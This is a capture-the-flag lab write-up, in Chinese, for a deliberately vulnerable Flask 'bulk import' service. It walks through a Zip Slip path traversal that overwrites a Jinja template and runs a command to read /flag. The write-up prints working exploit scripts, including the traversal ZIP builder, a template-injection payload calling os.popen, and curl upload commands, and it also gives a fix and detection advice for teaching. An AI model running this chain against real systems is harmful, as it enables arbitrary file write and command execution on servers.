# 23 批量导入 WriteUp

## 1. 关卡信息

- 系统：Quire Docs
- 栈：Python 3.12 / Flask 3.0.3 / SQLite / zipfile
- 容器端口：18323（宿主机）→ 8000（容器）
- 镜像名：23-bulk-import-web
- flag 环境变量：`PALA_FLAG` / `LAB_FLAG`，入口写入 `/flag`；未注入时拒绝启动

## 2. 环境与启动

```bash
cd upload-labs-next/systems/quire-docs/levels/23-bulk-import
docker compose -f docker/docker-compose.yaml up -d --build
```
依赖：flask==3.0.3、gunicorn==22.0.0 及其传递依赖，以 wheel 包形式放入 src/wheels/ 离线安装。
compose 限制：仅绑定 127.0.0.1:18323，mem_limit 512m，cpus 0.5，无特权。

## 3. 业务链路

玩家访问首页 → 左侧文档树列出知识库与文档 → 点「批量导入」→ 选择目标知识库并上传 ZIP → 导入完成后新文档出现在列表 → 点文档进入详情页 → 点「下载原始文件」走 /raw/ 下载。
正常流程还会先在首页浏览种子文档（快速上手、架构决策记录）。

## 4. 相关源码

关键文件：src/app.py。

- api_import()（约 116–174 行），脆弱点在第 150 行附近：
```python
dest = UPLOAD_DIR / name
dest.parent.mkdir(parents=True, exist_ok=True)
with zf.open(info, "r") as src, open(dest, "wb") as out:
    shutil.copyfileobj(src, out)
```
- UPLOAD_DIR = DATA_DIR / "uploads"（第 14 行），DATA_DIR = /data。
- 文件名校验（第 146 行）只拒绝空名与绝对路径开头，未过滤 ".."，也未对归一化后的路径做根目录断言。
- raw_file()（第 190–199 行）对 /raw/ 路径做了安全根断言，本身不可被穿越。

## 5. 根因

一句话：api_import() 把 ZIP 成员名原样拼进 UPLOAD_DIR，未拒绝 ".." 片段，也未校验归一化结果仍位于 uploads 根内，因此归档成员名可以指到容器内任意可写路径，形成任意文件写。

## 6. 复现步骤

本关的完整利用链是「Zip Slip 任意文件写 → 覆盖 Flask 模板 → 页面渲染时执行 Jinja 表达式读取 /flag」。
模板写入能立即生效依赖 app.config["TEMPLATES_AUTO_RELOAD"] = True（见排错记录）。

1. 启动服务，先确认正常导入可用：
```bash
cd upload-labs-next/systems/quire-docs/levels/23-bulk-import && docker compose -f docker/docker-compose.yaml up -d --build
# 普通 ZIP 导入
python3 - <<'PY'
import zipfile
with zipfile.ZipFile('normal.zip', 'w') as z:
    z.writestr('guide.md', '# guide')
PY
curl -F 'collection_id=1' -F 'archive=@normal.zip' http://127.0.0.1:18323/api/import
curl http://127.0.0.1:18323/raw/guide.md
```
2. 构造越界归档。uploads 根 /data/uploads，两层 .. 即到达容器根，再进 /app/templates：
```bash
python3 - <<'PY'
import zipfile
payload = "<div>{{ lipsum.__globals__['os'].popen('cat /flag').read() }}</div>"
with zipfile.ZipFile('escape.zip', 'w') as z:
    z.writestr('../../app/templates/index.html', payload)
PY
```
3. 上传并读取渲染结果：
```bash
curl -F 'collection_id=1' -F 'archive=@escape.zip' http://127.0.0.1:18323/api/import
curl http://127.0.0.1:18323/
# 响应体中出现 <注入的 flag>
```
4. 交叉验证 flag 确实来自容器内文件而非猜测：
```bash
docker exec quire-23 cat /flag
```

## 7. flag 获取与验证

首页渲染后的 HTML 中包含 <注入的 flag>，与容器内 /flag 内容一致（checks/solve.sh 有逐字符比对断言）。

### 验证与结果

1. pip 安装失败：docker/Dockerfile 原先在容器内使用 mirrors.0e7.cn 在线安装，构建时报 SSL: TLSV1_ALERT_INTERNAL_ERROR，无法取得 flask。改为在宿主用 pip download 取回 flask==3.0.3、gunicorn==22.0.0 及全部依赖的 cp312 wheel，放入 src/wheels/ 后以 pip --no-index --find-links 离线安装。取包命令：
```bash
python3 -m pip download flask==3.0.3 gunicorn==22.0.0 -d wheels \
  --python-version 3.12 --platform manylinux2014_x86_64 --only-binary=:all:
```
2. SQLite 查询崩溃：init_db() 用无 row_factory 的连接执行 SELECT 后按列名取 fetchone()["id"]，TypeError 导致进程退出；容器 restart 策略使数据库处于「集合已建、种子文档未写」的中间态。修复为按索引 fetchone()[0]，并将断言纳入 checks/solve.sh。
3. 模板覆盖后不生效：Flask 生产模式缓存模板，先访问过 / 后覆盖 index.html 不会重渲染。本关应用设置了 TEMPLATES_AUTO_RELOAD = True（教学场景的合理开发态配置），写入的模板随即生效。checks/solve.sh 按「先普通访问、再覆盖、再断言 flag」顺序固定该时序。
4. JSON 中文转义：Flask 默认 ensure_ascii=True，中文错误信息被转义成 \u 形式，最初断言按原文匹配失败。应用侧设置 app.json.ensure_ascii = False，使接口直接返回中文。

## 8. 修复建议

按代码层给三处：
1. api_import() 对成员名做拒绝与归一化双重校验：
```python
safe_root = UPLOAD_DIR.resolve()
target = (safe_root / name).resolve()
if not str(target).startswith(str(safe_root) + os.sep):
    errors.append({"name": name, "error": "invalid file name"})
    continue
dest = target
```
2. 限制解包目录为临时区，导入成功后按白名单扩展名移动。
3. 交付形态上不要把应用模板目录与应用数据放在同一可写树内；本关中 /data 与 /app/templates 的越界正是树布局造成的可达性。

## 9. 与真实来源的差异声明

本关是教学模拟，对应 Snyk Zip Slip 研究中的通用模式（https://security.snyk.io/research/zip-slip-vulnerability），未声称复现特定厂商 CVE。利用链的第二阶段（覆盖模板后由 Jinja 渲染读文件）是任意文件写在 Flask 应用上的典型后果演示，不是某个真实产品的既有漏洞链。

## 10. 检测与防御视角

- 静态检查：检索 zipfile/tarfile 用法中未做根目录断言的路径拼接。
- 运行时：对写入路径做 chroot/容器内最小可写面；对应用数据目录与应用代码目录做文件系统级分离。
